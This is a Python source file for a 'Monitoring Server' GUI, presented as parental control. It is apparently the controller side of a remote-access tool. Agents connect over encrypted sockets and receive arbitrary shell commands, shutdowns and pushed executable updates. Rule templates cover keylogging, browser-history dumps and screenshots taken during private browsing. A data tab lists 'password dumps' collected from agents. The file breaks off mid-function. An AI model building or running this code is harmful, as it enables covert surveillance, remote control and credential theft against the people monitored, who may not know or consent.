"""
Monitoring Server GUI
Professional interface for the parental monitoring system
"""

import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import threading
import queue
import socket
import os
from datetime import datetime
from time import sleep
import base64
import secrets
import base62

from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.padding import PKCS7
from cryptography.hazmat.backends import default_backend
import Serialize_pb2


class MonitoringServerGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Monitoring Server - Control Panel")
        self.root.geometry("1200x800")
        
        # Server state
        self.server_running = False
        self.client_socket = None
        self.current_connection = None
        self.current_addr = None
        self.symmetric_key = None
        self.message_queue = queue.Queue()
        
        # Configuration
        self.newest_version = "V1.1"
        self.file_name = 'AutoUpdate.exe'
        self.current_dir = os.path.dirname(__file__)
        self.newest_file = os.path.join(self.current_dir, "Versions", self.newest_version, self.file_name)
        
        self.setup_ui()
        self.start_message_processor()
        
    def setup_ui(self):
        """Setup the main UI layout"""
        # Menu bar
        menubar = tk.Menu(self.root)
        self.root.config(menu=menubar)
        
        file_menu = tk.Menu(menubar, tearoff=0)
        menubar.add_cascade(label="File", menu=file_menu)
        file_menu.add_command(label="Settings", command=self.show_settings)
        file_menu.add_separator()
        file_menu.add_command(label="Exit", command=self.on_closing)
        
        help_menu = tk.Menu(menubar, tearoff=0)
        menubar.add_cascade(label="Help", menu=help_menu)
        help_menu.add_command(label="About", command=self.show_about)
        
        # Main container with notebook (tabs)
        self.notebook = ttk.Notebook(self.root)
        self.notebook.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Tab 1: Dashboard
        self.dashboard_frame = ttk.Frame(self.notebook)
        self.notebook.add(self.dashboard_frame, text="Dashboard")
        self.setup_dashboard_tab()
        
        # Tab 2: Commands
        self.commands_frame = ttk.Frame(self.notebook)
        self.notebook.add(self.commands_frame, text="Commands")
        self.setup_commands_tab()
        
        # Tab 3: Rules
        self.rules_frame = ttk.Frame(self.notebook)
        self.notebook.add(self.rules_frame, text="Rules")
        self.setup_rules_tab()
        
        # Tab 4: Received Data
        self.data_frame = ttk.Frame(self.notebook)
        self.notebook.add(self.data_frame, text="Received Data")
        self.setup_data_tab()
        
        # Tab 5: Logs
        self.logs_frame = ttk.Frame(self.notebook)
        self.notebook.add(self.logs_frame, text="Server Logs")
        self.setup_logs_tab()
        
        # Status bar
        self.status_bar = ttk.Label(
            self.root, 
            text="Status: Not Connected", 
            relief=tk.SUNKEN, 
            anchor=tk.W
        )
        self.status_bar.pack(side=tk.BOTTOM, fill=tk.X)
        
    def setup_dashboard_tab(self):
        """Setup the dashboard tab"""
        # Server control frame
        control_frame = ttk.LabelFrame(self.dashboard_frame, text="Server Control", padding=10)
        control_frame.pack(fill=tk.X, padx=10, pady=10)
        
        # Server info
        info_frame = ttk.Frame(control_frame)
        info_frame.pack(fill=tk.X, pady=5)
        
        ttk.Label(info_frame, text="Listen Address:").grid(row=0, column=0, sticky=tk.W, padx=5)
        self.addr_entry = ttk.Entry(info_frame, width=20)
        self.addr_entry.insert(0, "localhost")
        self.addr_entry.grid(row=0, column=1, padx=5)
        
        ttk.Label(info_frame, text="Port:").grid(row=0, column=2, sticky=tk.W, padx=5)
        self.port_entry = ttk.Entry(info_frame, width=10)
        self.port_entry.insert(0, "8999")
        self.port_entry.grid(row=0, column=3, padx=5)
        
        # Start/Stop button
        btn_frame = ttk.Frame(control_frame)
        btn_frame.pack(fill=tk.X, pady=5)
        
        self.start_btn = ttk.Button(
            btn_frame, 
            text="Start Server", 
            command=self.toggle_server,
            style="Accent.TButton"
        )
        self.start_btn.pack(side=tk.LEFT, padx=5)
        
        # Connection info frame
        conn_frame = ttk.LabelFrame(self.dashboard_frame, text="Connection Info", padding=10)
        conn_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Connection details
        details_frame = ttk.Frame(conn_frame)
        details_frame.pack(fill=tk.BOTH, expand=True)
        
        ttk.Label(details_frame, text="Client Address:", font=("Arial", 10, "bold")).grid(
            row=0, column=0, sticky=tk.W, padx=5, pady=5
        )
        self.client_addr_label = ttk.Label(details_frame, text="Not Connected")
        self.client_addr_label.grid(row=0, column=1, sticky=tk.W, padx=5, pady=5)
        
        ttk.Label(details_frame, text="Client Version:", font=("Arial", 10, "bold")).grid(
            row=1, column=0, sticky=tk.W, padx=5, pady=5
        )
        self.client_version_label = ttk.Label(details_frame, text="N/A")
        self.client_version_label.grid(row=1, column=1, sticky=tk.W, padx=5, pady=5)
        
        ttk.Label(details_frame, text="Connection Time:", font=("Arial", 10, "bold")).grid(
            row=2, column=0, sticky=tk.W, padx=5, pady=5
        )
        self.conn_time_label = ttk.Label(details_frame, text="N/A")
        self.conn_time_label.grid(row=2, column=1, sticky=tk.W, padx=5, pady=5)
        
        ttk.Label(details_frame, text="Encryption:", font=("Arial", 10, "bold")).grid(
            row=3, column=0, sticky=tk.W, padx=5, pady=5
        )
        self.encryption_label = ttk.Label(details_frame, text="Not Established")
        self.encryption_label.grid(row=3, column=1, sticky=tk.W, padx=5, pady=5)
        
        # Activity log
        log_frame = ttk.LabelFrame(self.dashboard_frame, text="Activity Log", padding=10)
        log_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        self.activity_log = scrolledtext.ScrolledText(
            log_frame, 
            height=10, 
            wrap=tk.WORD,
            font=("Consolas", 9)
        )
        self.activity_log.pack(fill=tk.BOTH, expand=True)
        
    def setup_commands_tab(self):
        """Setup the commands tab"""
        # Command input frame
        input_frame = ttk.LabelFrame(self.commands_frame, text="Send Command", padding=10)
        input_frame.pack(fill=tk.X, padx=10, pady=10)
        
        # Command type selection
        type_frame = ttk.Frame(input_frame)
        type_frame.pack(fill=tk.X, pady=5)
        
        ttk.Label(type_frame, text="Command Type:").pack(side=tk.LEFT, padx=5)
        self.cmd_type_var = tk.StringVar(value="cmd")
        
        ttk.Radiobutton(
            type_frame, 
            text="CMD", 
            variable=self.cmd_type_var, 
            value="cmd"
        ).pack(side=tk.LEFT, padx=5)
        
        ttk.Radiobutton(
            type_frame, 
            text="Power", 
            variable=self.cmd_type_var, 
            value="Power"
        ).pack(side=tk.LEFT, padx=5)
        
        ttk.Radiobutton(
            type_frame, 
            text="Agent", 
            variable=self.cmd_type_var, 
            value="Agent"
        ).pack(side=tk.LEFT, padx=5)
        
        # Command input
        cmd_input_frame = ttk.Frame(input_frame)
        cmd_input_frame.pack(fill=tk.X, pady=5)
        
        ttk.Label(cmd_input_frame, text="Command:").pack(side=tk.LEFT, padx=5)
        self.cmd_entry = ttk.Entry(cmd_input_frame, width=50)
        self.cmd_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        self.cmd_entry.bind('<Return>', lambda e: self.send_command())
        
        ttk.Button(
            cmd_input_frame, 
            text="Send", 
            command=self.send_command
        ).pack(side=tk.LEFT, padx=5)
        
        # Quick commands
        quick_frame = ttk.LabelFrame(self.commands_frame, text="Quick Commands", padding=10)
        quick_frame.pack(fill=tk.X, padx=10, pady=10)
        
        quick_commands = [
            ("System Info", "cmd:systeminfo"),
            ("List Processes", "cmd:tasklist"),
            ("Network Status", "cmd:ipconfig /all"),
            ("Who Am I", "cmd:whoami"),
            ("Restart Agent", "Agent:RESTART"),
            ("Shutdown PC", "Power:SHUTDOWN"),
            ("Restart PC", "Power:RESTART"),
        ]
        
        for i, (label, cmd) in enumerate(quick_commands):
            row = i // 4
            col = i % 4
            ttk.Button(
                quick_frame, 
                text=label, 
                command=lambda c=cmd: self.quick_command(c)
            ).grid(row=row, column=col, padx=5, pady=5, sticky=tk.EW)
        
        # Command output
        output_frame = ttk.LabelFrame(self.commands_frame, text="Command Output", padding=10)
        output_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        self.cmd_output = scrolledtext.ScrolledText(
            output_frame, 
            height=15, 
            wrap=tk.WORD,
            font=("Consolas", 9),
            bg="#1e1e1e",
            fg="#d4d4d4"
        )
        self.cmd_output.pack(fill=tk.BOTH, expand=True)
        
    def setup_rules_tab(self):
        """Setup the rules configuration tab"""
        # Rules editor
        editor_frame = ttk.LabelFrame(self.rules_frame, text="Rules Configuration", padding=10)
        editor_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Toolbar
        toolbar = ttk.Frame(editor_frame)
        toolbar.pack(fill=tk.X, pady=5)
        
        ttk.Button(toolbar, text="Load Rules", command=self.load_rules).pack(side=tk.LEFT, padx=5)
        ttk.Button(toolbar, text="Save Rules", command=self.save_rules).pack(side=tk.LEFT, padx=5)
        ttk.Button(toolbar, text="Send to Agent", command=self.send_rules).pack(side=tk.LEFT, padx=5)
        ttk.Button(toolbar, text="Clear", command=self.clear_rules).pack(side=tk.LEFT, padx=5)
        
        # Rules text editor
        self.rules_editor = scrolledtext.ScrolledText(
            editor_frame,
            height=20,
            wrap=tk.WORD,
            font=("Consolas", 10)
        )
        self.rules_editor.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # Default rules template
        default_rules = """<rule>
    <once>Browser.HistoryDump()</once>
    <if>[Browser.IsPrivateMode()]
        {<every>[5]{System.ScreenShotDesktop()}</every>}
    </if>
    <if>[System.IsProcessRunning(steam)]
        {System.ShowMessage(No more Playing!); System.KillProcess(steam)}
    </if>
    <if>[Games.PlayTime(60)]
        {Games.KillAll()}
    </if>
</rule>"""
        self.rules_editor.insert("1.0", default_rules)
        
        # Rules help
        help_frame = ttk.LabelFrame(self.rules_frame, text="Rule Syntax Help", padding=10)
        help_frame.pack(fill=tk.X, padx=10, pady=10)
        
        help_text = """
Available Rule Actions:
• Browser.HistoryDump() - Dump browser history
• Browser.IsPrivateMode() - Check if private browsing
• Browser.CurrentSite() - Get current website
• System.ScreenShotDesktop() - Capture screenshot
• System.ShowMessage(text) - Show message to user
• System.KillProcess(name) - Kill process by name
• System.StartKeyLog() - Start keylogging
• System.StopKeyLog() - Stop keylogging
• Games.PlayTime(minutes) - Check game play time
• Games.KillAll() - Kill all games
• Special.SendMessage(text) - Send message to server
"""
        
        help_label = ttk.Label(help_frame, text=help_text, justify=tk.LEFT, font=("Consolas", 9))
        help_label.pack(anchor=tk.W)
        
    def setup_data_tab(self):
        """Setup the received data tab"""
        # Info frame at top
        info_frame = ttk.Frame(self.data_frame, padding=5)
        info_frame.pack(fill=tk.X, padx=10, pady=5)
        
        info_label = ttk.Label(
            info_frame,
            text="📦 Received Data - Shows screenshots, keylogs, browser history, and password dumps from agents",
            font=("Arial", 9),
            foreground="gray"
        )
        info_label.pack(anchor=tk.W)
        
        # Data tree
        tree_frame = ttk.LabelFrame(self.data_frame, text="Received Files", padding=10)
        tree_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=5)
        
        # Create treeview
        columns = ("Type", "Timestamp", "Size", "Info")
        self.data_tree = ttk.Treeview(tree_frame, columns=columns, show="tree headings")
        
        self.data_tree.heading("#0", text="Name")
        self.data_tree.heading("Type", text="Type")
        self.data_tree.heading("Timestamp", text="Timestamp")
        self.data_tree.heading("Size", text="Size")
        self.data_tree.heading("Info", text="Additional Info")
        
        self.data_tree.column("#0", width=250)
        self.data_tree.column("Type", width=120)
        self.data_tree.column("Timestamp", width=150)
        self.data_tree.column("Size", width=100)
        self.data_tree.column("Info", width=200)
        
        # Scrollbars
        vsb = ttk.Scrollbar(tree_frame, orient="vertical", command=self.data_tree.yview)
        hsb = ttk.Scrollbar(tree_frame, orient="horizontal", command=self.data_tree.xview)
        self.data_tree.configure(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        
        self.data_tree.grid(row=0, column=0, sticky="nsew")
        vsb.grid(row=0, column=1, sticky="ns")
        hsb.grid(row=1, column=0, sticky="ew")
        
        tree_frame.grid_rowconfigure(0, weight=1)
        tree_frame.grid_columnconfigure(0, weight=1)
        
        # Buttons
        btn_frame = ttk.Frame(tree_frame)
        btn_frame.grid(row=2, column=0, columnspan=2, pady=5, sticky=tk.EW)
        
        ttk.Button(btn_frame, text="📂 Open Folder", command=self.open_data_folder).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="🔄 Refresh", command=self.refresh_data_tree).pack(side=tk.LEFT, padx=5)
        ttk.Button(btn_frame, text="📁 Create Folders", command=self.create_data_folders).pack(side=tk.LEFT, padx=5)
        
        # Status label
        self.data_status_label = ttk.Label(btn_frame, text="No data received yet", foreground="gray")
        self.data_status_label.pack(side=tk.RIGHT, padx=10)
        
        # Initial population
        self.refresh_data_tree()
        
    def setup_logs_tab(self):
        """Setup the server logs tab"""
        # Log viewer
        log_frame = ttk.Frame(self.logs_frame, padding=10)
        log_frame.pack(fill=tk.BOTH, expand=True)
        
        # Toolbar
        toolbar = ttk.Frame(log_frame)
        toolbar.pack(fill=tk.X, pady=5)
        
        ttk.Button(toolbar, text="Clear Logs", command=self.clear_logs).pack(side=tk.LEFT, padx=5)
        ttk.Button(toolbar, text="Save Logs", command=self.save_logs).pack(side=tk.LEFT, padx=5)
        
        ttk.Label(toolbar, text="Filter:").pack(side=tk.LEFT, padx=5)
        self.log_filter_var = tk.StringVar(value="All")
        filter_combo = ttk.Combobox(
            toolbar, 
            textvariable=self.log_filter_var,
            values=["All", "Info", "Warning", "Error", "Debug"],
            state="readonly",
            width=10
        )
        filter_combo.pack(side=tk.LEFT, padx=5)
        filter_combo.bind("<<ComboboxSelected>>", lambda e: self.filter_logs())
        
        # Log text
        self.server_log = scrolledtext.ScrolledText(
            log_frame,
            height=25,
            wrap=tk.WORD,
            font=("Consolas", 9),
            bg="#f5f5f5"
        )
        self.server_log.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # Configure tags for colored logs
        self.server_log.tag_config("INFO", foreground="blue")
        self.server_log.tag_config("WARNING", foreground="orange")
        self.server_log.tag_config("ERROR", foreground="red")
        self.server_log.tag_config("DEBUG", foreground="gray")
        
    def log(self, message, level="INFO"):
        """Add log message"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        log_msg = f"[{timestamp}] [{level}] {message}\n"
        
        self.message_queue.put(("log", log_msg, level))
        
    def log_activity(self, message):
        """Add activity log message"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        activity_msg = f"[{timestamp}] {message}\n"
        
        self.message_queue.put(("activity", activity_msg))
        
    def start_message_processor(self):
        """Process messages from queue"""
        try:
            while True:
                msg_type, *data = self.message_queue.get_nowait()
                
                if msg_type == "log":
                    log_msg, level = data
                    self.server_log.insert(tk.END, log_msg, level)
                    self.server_log.see(tk.END)
                    
                elif msg_type == "activity":
                    activity_msg = data[0]
                    self.activity_log.insert(tk.END, activity_msg)
                    self.activity_log.see(tk.END)
                    
                elif msg_type == "status":
                    status_msg = data[0]
                    self.status_bar.config(text=f"Status: {status_msg}")
                    
                elif msg_type == "client_info":
                    info_type, value = data
                    if info_type == "address":
                        self.client_addr_label.config(text=value)
                    elif info_type == "version":
                        self.client_version_label.config(text=value)
                    elif info_type == "time":
                        self.conn_time_label.config(text=value)
                    elif info_type == "encryption":
                        self.encryption_label.config(text=value)
                        
                elif msg_type == "cmd_output":
                    output = data[0]
                    self.cmd_output.insert(tk.END, f"\n{output}\n")
                    self.cmd_output.see(tk.END)
                    
        except queue.Empty:
            pass
        finally:
            self.root.after(100, self.start_message_processor)
            
    def toggle_server(self):
        """Start or stop the server"""
        if not self.server_running:
            self.start_server()
        else:
            self.stop_server()
            
    def start_server(self):
        """Start the monitoring server"""
        try:
            host = self.addr_entry.get()
            port = int(self.port_entry.get())
            
            self.client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.client_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.client_socket.bind((host, port))
            self.client_socket.listen(1)
            
            self.server_running = True
            self.start_btn.config(text="Stop Server")
            self.addr_entry.config(state="disabled")
            self.port_entry.config(state="disabled")
            
            self.log(f"Server started on {host}:{port}")
            self.message_queue.put(("status", "Server Running - Waiting for connections..."))
            
            # Start server thread
            server_thread = threading.Thread(target=self.server_loop, daemon=True)
            server_thread.start()
            
        except Exception as e:
            self.log(f"Failed to start server: {e}", "ERROR")
            messagebox.showerror("Error", f"Failed to start server:\n{e}")
            
    def stop_server(self):
        """Stop the monitoring server"""
        self.server_running = False
        
        if self.current_connection:
            try:
                self.current_connection.close()
            except:
                pass
                
        if self.client_socket:
            try:
                self.client_socket.close()
            except:
                pass
                
        self.start_btn.config(text="Start Server")
        self.addr_entry.config(state="normal")
        self.port_entry.config(state="normal")
        
        self.log("Server stopped")
        self.message_queue.put(("status", "Server Stopped"))
        
    def server_loop(self):
        """Main server loop"""
        while self.server_running:
            try:
                self.log("Waiting for client connection...")
                conn, addr = self.client_socket.accept()
                
                self.current_connection = conn
                self.current_addr = addr
                
                self.log(f"Client connected from {addr}")
                self.log_activity(f"New connection from {addr[0]}:{addr[1]}")
                
                self.message_queue.put(("client_info", "address", f"{addr[0]}:{addr[1]}"))
                self.message_queue.put(("client_info", "time", datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
                self.message_queue.put(("status", f"Connected to {addr[0]}:{addr[1]}"))
                
                # Handle client
                self.handle_client(conn, addr)
                
            except Exception as e:
                if self.server_running:
                    self.log(f"Server error: {e}", "ERROR")
                    
    def handle_client(self, conn, addr):
        """Handle client connection"""
        try:
            # Receive initial message
            data = conn.recv(512)
            if not data:
                return
                
            msg = data.decode()
            self.log(f"Received: {msg[:50]}...")
            
            if not self.check_if_message_is_valid(msg):
                self.log("Invalid message format", "ERROR")
                conn.send(b"Invalid message format")
                return
                
            # Handle public key exchange
            if self.convert_to_readable_message(msg) == "Public:":
                self.handle_key_exchange(conn, addr)
                
        except Exception as e:
            self.log(f"Client handler error: {e}", "ERROR")
            
    def handle_key_exchange(self, conn, addr):
        """Handle RSA key exchange and establish symmetric encryption"""
        try:
            # Receive public key
            data = conn.recv(2048)
            msg = data.decode()
            
            if not self.check_if_message_is_valid(msg):
                self.log("Invalid public key message", "ERROR")
                return
                
            client_public_key = self.convert_to_readable_message(msg)
            self.log("Received client public key")
            
            # Generate symmetric key
            k = RSA.import_key(client_public_key.encode('ascii'))
            k_cipher = PKCS1_v1_5.new(k)
            self.symmetric_key = secrets.token_bytes(32)
            
            encrypted = k_cipher.encrypt(self.symmetric_key)
            self.log("Generated symmetric key")
            
            # Send encrypted symmetric key
            conn.send(
                self.convert_to_client_readable_message(
                    base64.b64encode(encrypted).decode()
                ).encode('utf-8')
            )
            
            # Verify key exchange
            data = conn.recv(512)
            msg = data.decode()
            
            if not self.check_if_message_is_valid(msg):
                return
                
            if self.decrypt(
                self.convert_to_readable_message(msg).encode(), 
                self.symmetric_key
            ) == b'GOT_SYMMETRIC_KEY':
                self.log("Key exchange successful!")
                self.message_queue.put(("client_info", "encryption", "AES-256 Established"))
                
                # Send verification
                conn.send(
                    self.convert_to_client_readable_message(
                        self.encrypt(b"VERIFIED_CLIENT_SERVER_SYMMETRIC_KEY", self.symmetric_key)
                    ).decode().encode('utf-8')
                )
                
                # Get version
                data = conn.recv(512)
                msg = data.decode()
                
                if not self.check_if_message_is_valid(msg):
                    return
                    
                msg = self.convert_to_readable_message(msg)
                msg = self.decrypt(msg, self.symmetric_key).decode('utf-8')
                
                version = msg.split("My Version is ")[1]
                self.log(f"Client version: {version}")
                self.message_queue.put(("client_info", "version", version))
                
                if version == self.newest_version:
                    # Version is up to date
                    conn.send(
                        self.convert_to_client_readable_message(
                            self.encrypt(b"none", self.symmetric_key)
                        ).decode().encode('utf-8')
                    )
                    
                    # Test interrupts
                    if self.test_interrupts(conn):
                        # Wait for ready
                        data = conn.recv(512)
                        msg = data.decode()
                        msg1 = self.decrypt(
                            self.convert_to_readable_message(msg).encode(), 
                            self.symmetric_key
                        )
                        
                        if msg1 == b'INTERRUPT_READY_FOR_COMMAND':
                            self.log("Agent ready for commands")
                            self.log_activity("Agent ready - Awaiting commands")
                            
                            # Check for rules request
                            data = conn.recv(512)
                            msg = data.decode()
                            msg1 = self.decrypt(
                                self.convert_to_readable_message(msg).encode(),
                                self.symmetric_key
                            )
                            
                            if msg1 == b'rules?':
                                self.log("Agent requesting rules")
                                self.send_initial_rules(conn)
                                
                            # Start command receiver thread
                            receiver_thread = threading.Thread(
                                target=self.receive_command_output_or_protobuf,
                                args=(conn, self.symmetric_key),
                                daemon=True
                            )
                            receiver_thread.start()
                else:
                    # Send update
                    self.log(f"Client version outdated. Sending update...")
                    self.send_update(conn)
                    
        except Exception as e:
            self.log(f"Key exchange error: {e}", "ERROR")
            
    def test_interrupts(self, conn):
        """Test interrupt system"""
        try:
            data = conn.recv(512)
            msg = data.decode()
            
            if self.decrypt(
                self.convert_to_readable_message(msg).encode(),
                self.symmetric_key
            ) == b'INTERRUPT_TEST':
                self.log("Testing interrupts...")
                
                # Send test command
                conn.send(
                    self.convert_to_client_readable_message(
                        self.encrypt(b"whoami", self.symmetric_key)
                    ).decode().encode('utf-8')
                )
                
                # Get response (command output)
                data = conn.recv(512)
                msg = data.decode()
                msg = self.convert_to_readable_message(msg)
                msg = self.decrypt(msg, self.symmetric_key).decode('utf-8')
                
                self.log(f"Interrupt test result: {msg}")
                
                # Wait for second message - check if it's INTERRUPT_TEST_FAIL
                data = conn.recv(512)
                msg = data.decode()
                
                if self.decrypt(
                    self.convert_to_readable_message(msg).encode(),
                    self.symmetric_key
                ) == b'INTERRUPT_TEST_FAIL':
                    self.log("INTERRUPT_TEST_FAIL", "ERROR")
                    return False
                else:
                    # Send confirmation
                    conn.send(
                        self.convert_to_client_readable_message(
                            self.encrypt(b"INTERRUPT_TEST_SERVER_CONFIRM", self.symmetric_key)
                        ).decode().encode('utf-8')
                    )
                    
                    self.log("Interrupt test passed!")
                    return True
                    
        except Exception as e:
            self.log(f"Interrupt test failed: {e}", "ERROR")
            
        return False
        
    def send_initial_rules(self, conn):
        """Send initial rules to agent"""
        try:
            conn.send(
                self.convert_to_client_readable_message(
                    self.encrypt(b'yes', self.symmetric_key)
                ).decode().encode('utf-8')
            )
            
            # Get rules from editor
            rules = self.rules_editor.get("1.0", tk.END).strip()
            
            if rules:
                conn.send(
                    self.convert_to_client_readable_message(
                        self.encrypt(rules.encode('utf-8'), self.symmetric_key)
                    ).decode().encode('utf-8')
                )
                
                self.log("Rules sent to agent")
                self.log_activity("Rules configuration sent")
            else:
                self.log("No rules configured", "WARNING")
                
        except Exception as e:
            self.log(f"Failed to send rules: {e}", "ERROR")
            
    def send_update(self, conn):
        """Send agent update"""
        try:
            conn.send(
                self.convert_to_client_readable_message(
                    self.encrypt(b"update", self.symmetric_key)
                ).decode().encode('utf-8')
            )
            
            file_size = os.path.getsize(self.newest_file)
            conn.send(
                self.convert_to_client_readable_message(
                    self.encrypt(
                        bytes(f"{file_size}<|>{self.file_name}", encoding='ascii'),
                        self.symmetric_key
                    )
                )
            )
            
            sleep(1)
            
            # Send file
            with open(self.newest_file, "rb") as f:
                while chunk := f.read(1024):
                    encrypted = self.convert_to_client_readable_message(
                        self.encrypt(chunk, self.symmetric_key)
                    ).decode().encode('utf-8')
                    
                    conn.sendall(len(encrypted).to_bytes(4, "big"))
                    conn.sendall(encrypted)
                    
                conn.sendall((0).to_bytes(4, "big"))
                
            self.log("Update sent successfully")
            
        except Exception as e:
            self.log(f"Failed to send update: {e}", "ERROR")
            
    def receive_command_output_or_protobuf(self, conn, symmetric_key):
        """Receive command outputs and protobuf messages"""
        while self.server_running and conn:
            try:
                data = conn.recv(512)
                if not data:
                    self.log("Connection closed by agent", "WARNING")
                    break
                
                # Try to decrypt the message header
                try:
                    output = data.decode()
                    output = self.decrypt(
                        self.convert_to_readable_message(output).encode(),
                        symmetric_key
                    ).decode('utf-8')
                except Exception as decrypt_error:
                    self.log(f"Failed to decrypt message header: {decrypt_error}", "WARNING")
                    self.log(f"Raw data (first 100 bytes): {data[:100]}", "DEBUG")
                    # Skip this message and continue
                    continue
                
                # Log the raw output first (important for debugging)
                self.log(f"Received message header: {output}", "DEBUG")
                
                # Parse message header
                try:
                    msg_type = output.split(":")[0]
                    size = int(output.split(":")[1])
                except (IndexError, ValueError) as parse_error:
                    self.log(f"Failed to parse message header: {parse_error}", "WARNING")
                    self.log(f"Header content: {output}", "DEBUG")
                    continue
                
                self.log(f"Message type: {msg_type}, Size: {size}", "DEBUG")
                
                if size != 0:
                    try:
                        if msg_type == "Command":
                            self.handle_command_output(conn, output, size, symmetric_key)
                        elif msg_type == "ProtoBuf":
                            self.handle_protobuf_message(conn, output, size, symmetric_key)
                        else:
                            self.log(f"Unknown message type: {msg_type}", "WARNING")
                    except Exception as handler_error:
                        self.log(f"Handler error for {msg_type}: {handler_error}", "ERROR")
                        import traceback
                        self.log(traceback.format_exc(), "ERROR")
                        # Continue receiving despite handler error
                else:
                    # Handle zero-size messages (acknowledgments, etc.)
                    self.log(f"Received zero-size {msg_type} message", "DEBUG")
                        
            except Exception as e:
                self.log(f"Receive loop error: {e}", "ERROR")
                import traceback
                self.log(traceback.format_exc(), "ERROR")
                # Don't break - continue trying to receive
                continue
                
    def handle_command_output(self, conn, header, size, symmetric_key):
        """Handle command output reception - matches original Python script"""
        try:
            cmd_id = header.split(":")[2]
            self.log(f"Size: {size}")
            self.log(f"ID: {cmd_id}")
            
            total_decrypted = 0
            decrypted_output = b""
            buffer = b""
            
            # Process chunks until we've received all the data
            while total_decrypted < int(size):
                # Receive more data
                data = conn.recv(4096)
                if not data:
                    break
                buffer += data
                
                # Process all complete chunks in the buffer
                while b"<-Brother|" in buffer:
                    # Find the end of the current chunk
                    end_marker = b"<-Brother|"
                    end_pos = buffer.find(end_marker) + len(end_marker)
                    
                    # Extract one complete chunk
                    chunk = buffer[:end_pos]
                    buffer = buffer[end_pos:]  # Keep remaining data for next iteration
                    
                    # Decrypt this chunk
                    try:
                        chunk_str = chunk.decode()
                        if self.check_if_message_is_valid(chunk_str):
                            readable_chunk = self.convert_to_readable_message(chunk_str)
                            decrypted_chunk = self.decrypt(readable_chunk.encode(), symmetric_key)
                            decrypted_output += decrypted_chunk
                            total_decrypted += len(decrypted_chunk)
                    except Exception as e:
                        self.log(f"Error decrypting chunk: {e}", "ERROR")
                        break
                    
                    # Check if we're done
                    if total_decrypted >= int(size):
                        break
            
            # Decode the output
            output = decrypted_output.decode('utf-8')
            self.log(output)  # Print output like original script
            
            # Send to display
            self.message_queue.put(("cmd_output", output))
            
            # Check size match
            self.log(f"Total Received: {len(output)} / Size: {size}")
            if int(size) != len(output):
                # Size mismatch - try to resend up to 3 times
                for z in range(3):
                    self.log("Size mismatch, requesting resend...")
                    conn.send(
                        self.convert_to_client_readable_message(
                            self.encrypt(b"INTERRUPT_MESSAGE_INVALID<|:|>" + f"{cmd_id}".encode(), symmetric_key)
                        ).decode().encode('utf-8')
                    )
                    
                    # Receive resend header
                    data = conn.recv(102400)
                    output = data.decode()
                    output = self.decrypt(
                        self.convert_to_readable_message(str(output)).encode(),
                        symmetric_key
                    ).decode('utf-8')
                    self.log(output)
                    
                    # Parse resend header - NOTE: Different format! Command:id:size (not Command:size:id)
                    MsgType = output.split(":")[0]
                    cmd_id = output.split(":")[1]  # Different position!
                    size = output.split(":")[2]     # Different position!
                    self.log(MsgType)
                    
                    if MsgType == "Command":
                        self.log(f"Size: {size}")
                        self.log(f"ID: {cmd_id}")
                        
                        total_decrypted = 0
                        decrypted_output = b""
                        buffer = b""
                        
                        # Process chunks until we've received all the data
                        while total_decrypted < int(size):
                            # Receive more data
                            data = conn.recv(102400)
                            if not data:
                                break
                            buffer += data
                            
                            # Process all complete chunks in the buffer
                            while b"<-Brother|" in buffer:
                                # Find the end of the current chunk
                                end_marker = b"<-Brother|"
                                end_pos = buffer.find(end_marker) + len(end_marker)
                                
                                # Extract one complete chunk
                                chunk = buffer[:end_pos]
                                buffer = buffer[end_pos:]  # Keep remaining data for next iteration
                                
                                # Decrypt this chunk
                                try:
                                    chunk_str = chunk.decode()
                                    if self.check_if_message_is_valid(chunk_str):
                                        readable_chunk = self.convert_to_readable_message(chunk_str)
                                        decrypted_chunk = self.decrypt(readable_chunk.encode(), symmetric_key)
                                        decrypted_output += decrypted_chunk
                                        total_decrypted += len(decrypted_chunk)
                                except Exception as e:
                                    self.log(f"Error decrypting chunk: {e}", "ERROR")
                                    break
                                
                                # Check if we're done
                                if total_decrypted >= int(size):
                                    break
                        
                        output = decrypted_output
                    
                    self.log(output.decode('utf-8'))
                    
                    # Send to display
                    self.message_queue.put(("cmd_output", output.decode('utf-8')))
                    
                    # Check if size matches now
                    if int(size) == len(output):
                        conn.send(
                            self.convert_to_client_readable_message(
                                self.encrypt(b"INTERRUPT_MESSAGE_VALID<|:|>" + cmd_id.encode(), symmetric_key)
                            ).decode().encode('utf-8')
                        )
                        self.log(f"✅ Command output received successfully after retry (ID: {cmd_id})")
                        break
                
                # After 3 retries, check if still mismatched
                if int(size) != len(output):
                    self.log("Size mismatch persists after 3 retries - reporting", "ERROR")
            else:
                # Size matches on first try
                conn.send(
                    self.convert_to_client_readable_message(
                        self.encrypt(b"INTERRUPT_MESSAGE_VALID<|:|>" + cmd_id.encode(), symmetric_key)
                    ).decode().encode('utf-8')
                )
                self.log(f"✅ Command output received successfully (ID: {cmd_id})")
                
        except Exception as e:
            self.log(f"❌ Command output handler error: {e}", "ERROR")
            import traceback
            self.log(traceback.format_exc(), "ERROR")
            
    def handle_protobuf_message(self, conn, header, size, symmetric_key):
        """Handle protobuf message reception"""
        try:
            protobuf_type = header.split(":")[2]
            self.log(f"Receiving {protobuf_type} (Size: {size})")
            self.log(f"Starting protobuf reception for {protobuf_type}", "DEBUG")
            
            total_decrypted = 0
            decrypted_output = b""
            buffer = b""
            
            while total_decrypted < size:
